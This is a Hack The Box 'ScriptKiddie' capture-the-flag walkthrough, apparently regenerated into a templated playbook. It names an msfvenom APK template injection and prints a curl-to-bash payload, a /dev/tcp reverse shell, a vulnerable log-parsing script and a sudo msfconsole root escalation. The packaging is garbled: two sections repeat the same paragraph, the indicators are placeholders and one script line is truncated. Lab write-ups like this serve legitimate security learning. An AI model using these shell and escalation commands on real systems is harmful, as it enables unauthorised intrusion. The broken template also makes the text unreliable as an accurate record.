# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6F61EFBE9D9C77AA`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/ScriptKiddie/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/ScriptKiddie/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, enumerate ports and web-contents 22/tcp ssh 5000/tcp http Werkzeug httpd 0.16.1 (Python 3.8.5) To be honest, I think this version of Werkzeug must have some exploits Werkzeug - 'Debug Shell' Command Execution https://github.com/its-arun/Werkzeug-Debug-RCE.git From the index page, we can know this is a nmap and metasploit usage website. So let's check the command injections: Given that all three of these seem to be running binaries from a Linux system, I’ll try command injection in each input, but without luck. Any non-alphanumeric characters in the searchsploit box lead to this warning stop hacking me - well hack you back Thus we can try to get some vulners of nmap or Metasploits By checking the Exploit-db, there is nothing high-risk vulners for nmap, but there is something interesting for MSF Metasploit Framework 6.0.11 - msfvenom APK template command injection So cool, the best rce

## Concept

1, enumerate ports and web-contents 22/tcp ssh 5000/tcp http Werkzeug httpd 0.16.1 (Python 3.8.5) To be honest, I think this version of Werkzeug must have some exploits Werkzeug - 'Debug Shell' Command Execution https://github.com/its-arun/Werkzeug-Debug-RCE.git From the index page, we can know this is a nmap and metasploit usage website. So let's check the command injections: Given that all three of these seem to be running binaries from a Linux system, I’ll try command injection in each input, but without luck. Any non-alphanumeric characters in the searchsploit box lead to this warning stop hacking me - well hack you back Thus we can try to get some vulners of nmap or Metasploits By checking the Exploit-db, there is nothing high-risk vulners for nmap, but there is something interesting for MSF Metasploit Framework 6.0.11 - msfvenom APK template command injection So cool, the best rce

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
# Change me
payload = 'curl {target_ip}/shell.sh|bash'

# make the shell.sh
#!/bin/bash
bash -i >& /dev/tcp/{target_ip}/1337 0>&1

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
#!/bin/bash

log=/home/kid/logs/hackers

cd /home/pwn/
cat $log | cut -d' ' -f3- | sort -u | while read ip; do
    sh -c "nmap --top-ports 10 -oN recon/${ip}.nmap ${ip} 2>&1 >/dev/null" &
done

if [[ $(wc -l  $log; fi

Reviewing the script, it is setting the log variable to /home/kid/logs/hackers. Next, it is changing the directory to the /home/pwn directory. After changing the directory, it uses cat to read the log file. Next, it uses space as a delimiter on the third field. It then passes the results to a while loop as an IP address and uses nmap to scan the IP.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Matching Defaults entries for pwn on scriptkiddie:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User pwn may run the following commands on scriptkiddie:
    (root) NOPASSWD: /opt/metasploit-framework-6.0.9/msfconsole

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
irb
system("/bin/bash")

Then we can run /bin/bash as root
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/ScriptKiddie/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/ScriptKiddie/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
